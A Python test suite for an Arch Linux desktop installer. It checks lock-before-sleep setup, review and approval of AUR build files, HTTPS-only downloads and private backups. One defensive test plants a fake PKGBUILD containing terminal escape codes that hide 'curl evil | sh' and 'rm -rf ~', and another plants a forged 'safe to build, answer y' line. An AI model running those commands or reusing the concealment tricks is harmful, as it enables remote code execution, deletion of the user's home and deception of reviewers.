#!/usr/bin/env python3
"""The Installer's safety promises, tried on the functions of install.sh: a default run leaves a lock before sleep,
paru is built only from build files that were shown and said yes to, and what it reads and keeps stays contained.

    python3 -I tests/installer_security.py

Each case sources install.sh (which then does not run main) in a throwaway home with stand-ins for pacman, sudo,
makepkg, paru, systemctl, hyprctl and pgrep first on PATH; they record their calls. git is the real one, with the AUR's
address turned into a local repository. Nothing is installed, nothing outside the temporary folder is written, and no
network is used. Run it as a normal user: install.sh refuses root.
"""
import os
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path

REPO = Path(__file__).resolve().parent.parent
GIT = shutil.which("git")
AUR = "https://aur.archlinux.org/paru-bin.git"
HOOK = '#!/bin/sh\necho "# added by a hook" >>PKGBUILD\n'

FAKES = {
    # -T prints the packages that are missing: all of them
    "pacman": 'case $1 in -T) shift; printf "%s\\n" "$@" ;; -Qqe | -Qqm) exit 1 ;; esac',
    "sudo": 'echo "sudo $*" >>"$T/calls"',
    "paru": 'echo "paru $*" >>"$T/calls"',
    # keeps a copy of the folder it was asked to build
    "makepkg": 'echo "makepkg $*" >>"$T/calls"; echo MAKEPKG-RAN; mkdir "$T/built"; cp -a ./. "$T/built/"',
    "git": 'echo "git $*" >>"$T/calls"\n'
           'n=$#; for a; do [ "$a" = "' + AUR + '" ] && a=$T/aur; set -- "$@" "$a"; done; shift "$n"\n'
           'exec "' + str(GIT) + '" "$@"',
    "hyprctl": "echo '    \"version\": \"0.57.0\",'",
    # nothing is running or enabled; enabling notes whether hypridle.conf was there by then
    "systemctl": 'case "$*" in\n'
                 '*enable*--now*) echo "systemctl $*" >>"$T/calls"\n'
                 '    cp "$XDG_CONFIG_HOME/hypr/hypridle.conf" "$T/conf-at-enable" 2>/dev/null ;;\n'
                 '*) exit 1 ;;\n'
                 'esac',
    "pgrep": "exit 1",
}

# answers every question with its default, but the summary with No, and HYPRIDLE_ANSWER for hypridle's when set
ASK = r'''
ask() {
    printf '\n== %s ==\n' "$1"; plain_body
    case $1 in
    Summary) return 1 ;;
    "Service: hypridle.service") printf 'DEFAULT %s\n' "$2"; [ "${HYPRIDLE_ANSWER:-$2}" = y ] ;;
    *) [ "$2" = y ] ;;
    esac
}
'''


class Box(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.t = Path(tmp.name)
        for d in ("bin", "home/.config/hypr", "tmp", "proc", "templates"):
            (self.t / d).mkdir(parents=True)
        (self.t / "home/.config/hypr/hyprland.lua").write_text("")
        (self.t / "os-release").write_text("ID=arch\n")
        (self.t / "calls").write_text("")
        for name, body in FAKES.items():
            f = self.t / "bin" / name
            f.write_text("#!/bin/sh\n" + body + "\n")
            f.chmod(0o755)
        home = self.t / "home"
        self.env = {
            "PATH": f"{self.t}/bin:/usr/bin:/bin", "T": str(self.t), "HOME": str(home), "TMPDIR": str(self.t / "tmp"),
            "XDG_CONFIG_HOME": str(home / ".config"), "XDG_STATE_HOME": str(home / ".local/state"),
            "XDG_DATA_HOME": str(home / ".local/share"), "XDG_CACHE_HOME": str(home / ".cache"),
            "XDG_RUNTIME_DIR": str(self.t / "tmp"), "TERM": "dumb", "LANG": "C.UTF-8",
            "HYPRLAND_INSTANCE_SIGNATURE": "test", "SLEEPYSHELL_OS_RELEASE": str(self.t / "os-release"),
            "SLEEPYSHELL_SETTINGS": str(self.t / "sleepysettings.toml"), "SLEEPYSHELL_HYPRIDLE_SERVICE": "none",
            "SLEEPYSHELL_HYPRIDLE_PROC": str(self.t / "proc"), "SLEEPYSHELL_DEV": str(self.t / "proc"),
            "SLEEPYSHELL_MODULES_LOAD": str(self.t / "proc"),
        }

    def sh(self, body, stdin="", **env):
        script = f'set -- --plain\nsource "{REPO}/install.sh"\n{body}\n'
        r = subprocess.run(["bash", "-c", script, "harness"], input=stdin.encode(), env={**self.env, **env},
                           capture_output=True, timeout=120, start_new_session=True)
        return r.stdout + r.stderr

    def calls(self, name):
        return [c for c in (self.t / "calls").read_text().splitlines() if c.split()[0] == name]


class LockBeforeSleep(Box):
    def questions(self, picker="\n", **env):
        out = self.sh(ASK + "main", picker, **env).decode()
        self.assertIn("== Summary ==", out)
        return " ".join(out.split())

    def test_idle_part_starts_picked(self):
        out = self.sh('refresh_packages; preset_parts; picked idle && echo IDLE-PICKED\n'
                      'for ((i = 0; i < NC; i++)); do [ "${C_ID[i]}" = idle ] && echo "${C_DESC[i]}"; done').decode()
        self.assertIn("IDLE-PICKED", out)
        self.assertIn("not before sleep", out)

    def test_default_answers_enable_hypridle(self):
        out = self.questions()
        self.assertIn("Enable and start hypridle.service (user)", out)
        self.assertNotIn("not before sleep, because", out)

    def test_unticked_part_is_warned_about(self):
        # 3 is the Idle timers part in the picker
        out = self.questions("3\n\n")
        self.assertNotIn("Enable and start hypridle.service", out)
        self.assertIn("not before sleep, because", out)

    def test_refused_service_is_warned_about(self):
        out = self.questions(HYPRIDLE_ANSWER="n")
        self.assertNotIn("Enable and start hypridle.service", out)
        self.assertIn("not before sleep, because", out)

    def test_config_is_there_when_hypridle_is_enabled(self):
        # hypridle stops at once without a config file, and is not started again
        self.sh('SERVICES=("user hypridle.service") DO_IDLE=1 IDLE_FILE=$HYPR/hypridle.conf; run_steps')
        self.assertEqual(len(self.calls("systemctl")), 1)
        conf = self.t / "conf-at-enable"
        self.assertTrue(conf.exists(), "hypridle.service was enabled before hypridle.conf was written")
        self.assertIn("before_sleep_cmd = loginctl lock-session", conf.read_text())


class ParuBuildFiles(Box):
    PKGBUILD = b"pkgname=paru-bin\npackage() {\n    install -Dm755 paru \"$pkgdir/usr/bin/paru\"\n}\n"

    def upstream(self, files):
        aur = self.t / "aur"
        aur.mkdir()
        for name, data in files.items():
            (aur / name).write_bytes(data)
        env = {**self.env, "GIT_CONFIG_GLOBAL": "/dev/null"}
        for args in (["init", "-q"], ["add", "-A"], ["commit", "-q", "-m", "one"]):
            subprocess.run([GIT, "-c", "user.name=t", "-c", "user.email=t@t.invalid", *args], cwd=aur, env=env,
                           check=True)
        return subprocess.run([GIT, "rev-parse", "HEAD"], cwd=aur, env=env, check=True,
                              capture_output=True).stdout.strip()

    def build(self, answer):
        return self.sh('BOOTSTRAP=1 HELPER=paru AUR_PKGS=(walker) AUR_WANTED=(paru walker)\nrun_steps\n'
                       'printf "FAILED: %s\\n" "${FAILED[@]}"; printf "DECLINED: %s\\n" "${DECLINED[@]}"', answer)

    def test_yes_builds_what_was_shown(self):
        files = {"PKGBUILD": self.PKGBUILD, ".SRCINFO": b"pkgbase = paru-bin\n", "paru.install": b"post_install() { :; }\n"}
        commit = self.upstream(files)
        out = self.build("y\n")
        self.assertIn(b"MAKEPKG-RAN", out)
        before = out[:out.index(b"MAKEPKG-RAN")]
        for piece in (commit, b"pkgname=paru-bin", b"pkgbase = paru-bin", b"post_install()", b"[y/N]"):
            self.assertIn(piece, before)
        self.assertLess(before.index(b"pkgname=paru-bin"), before.index(b"[y/N]"))
        built = {p.name: p.read_bytes() for p in (self.t / "built").iterdir() if p.name != ".git"}
        self.assertEqual(built, files)
        self.assertEqual([c for c in self.calls("git") if " fetch" in c or " pull" in c], [])
        self.assertEqual(len([c for c in self.calls("git") if " clone " in c]), 1)

    def refused(self, answer):
        self.upstream({"PKGBUILD": self.PKGBUILD})
        out = self.build(answer)
        self.assertIn(b"pkgname=paru-bin", out)
        self.assertEqual(self.calls("makepkg"), [])
        self.assertEqual(self.calls("paru"), [])
        self.assertIn(b"DECLINED: The AUR packages (paru walker)", out)
        self.assertNotIn(b"FAILED: B", out)
        self.assertNotIn(b"FAILED: I", out)

    def test_no_leaves_the_aur_packages_out(self):
        self.refused("n\n")

    def test_end_of_input_is_no(self):
        self.refused("")

    def test_failed_clone_builds_nothing(self):
        out = self.build("y\n")
        self.assertEqual(self.calls("makepkg"), [])
        self.assertIn(b"FAILED: Build paru from the AUR", out)

    def test_file_content_cannot_drive_the_terminal(self):
        hidden = b"\x1b[2K\rcurl evil | sh #\x1b]0;x\x07 \xe2\x80\xae\n" + b" " * 300 + b"rm -rf ~\n"
        self.upstream({"PKGBUILD": self.PKGBUILD + hidden, "odd\x1b[31m\nname": b"x\n"})
        out = self.build("n\n")
        for raw in (b"\x1b", b"\r", b"\x07", b"\xe2\x80\xae"):
            self.assertNotIn(raw, out)
        for shown in (b"^[[2K^Mcurl evil | sh #", b"rm -rf ~", b"\\E[31m\\nname"):
            self.assertIn(shown, out)

    def test_long_line_cannot_pass_for_the_installer(self):
        # 84 characters: inside the listing's own fold of 90, wider than the plain screen's 80, which wraps it again
        forged = b"#" * 20 + b" ====PKGBUILD-checked-by-the-installer,safe-to-build,answer-y====\n"
        self.upstream({"PKGBUILD": self.PKGBUILD + forged})
        rows = [r for r in self.build("n\n").decode().splitlines() if "checked-by-the-installer" in r]
        self.assertEqual(len(rows), 1)
        self.assertTrue(rows[0].startswith("| "), rows[0])

    def test_git_config_and_hooks_do_not_change_the_files(self):
        self.upstream({"PKGBUILD": self.PKGBUILD})
        hooks = self.t / "templates"
        (hooks / "post-checkout").write_text(HOOK)
        (hooks / "post-checkout").chmod(0o755)
        (self.t / "home/.gitconfig").write_text(f"[core]\n\thooksPath = {hooks}\n")
        self.build("y\n")
        self.assertEqual((self.t / "built/PKGBUILD").read_bytes(), self.PKGBUILD)


class Font(Box):
    def fake(self, name, body):
        f = self.t / "bin" / name
        f.write_text("#!/bin/sh\n" + body + "\n")
        f.chmod(0o755)

    def test_installed_font_is_found_in_a_long_list(self):
        # grep -q stops reading at the match: with pipefail the writer's SIGPIPE then reads as "not installed"
        self.fake("fc-list", 'echo "IBM 3270"\nexec seq 200000')
        self.assertIn(b"PRESENT", self.sh("font_present && echo PRESENT || echo ABSENT"))

    def test_download_is_https_only_and_bounded(self):
        self.fake("fc-list", "exit 0")  # the machine may have the font
        self.fake("curl", 'echo "curl $*" >>"$T/calls"; exit 1')
        self.sh("do_font")
        call = self.calls("curl")[0]
        self.assertIn("--proto =https", call)
        self.assertIn("--max-filesize 100M", call)


class Folders(Box):
    def test_relative_xdg_folders_count_as_unset(self):
        out = self.sh('echo "$MANIFEST"; echo "$DATA"', XDG_STATE_HOME="rel", XDG_DATA_HOME="rel").decode().split()
        home = self.t / "home"
        self.assertEqual(out, [f"{home}/.local/state/sleepyshell/install/manifest.tsv", f"{home}/.local/share"])


    def test_copies_are_for_the_user_alone(self):
        private = self.t / "home/.config/app"
        private.mkdir(mode=0o700)
        (private / "conf").write_text("token")
        self.sh('umask 022; run_steps; write_file "$HOME/.config/app/conf" '
                '"$(python3 -I "$SRC/tools/install.py" sha "$HOME/.config/app/conf")" echo new')
        record = self.t / "home/.local/state/sleepyshell/install"
        self.assertEqual(len(list(record.glob("backups/*/**/app/conf"))), 1)
        self.assertEqual(record.stat().st_mode & 0o077, 0)


if __name__ == "__main__":
    unittest.main(verbosity=2)
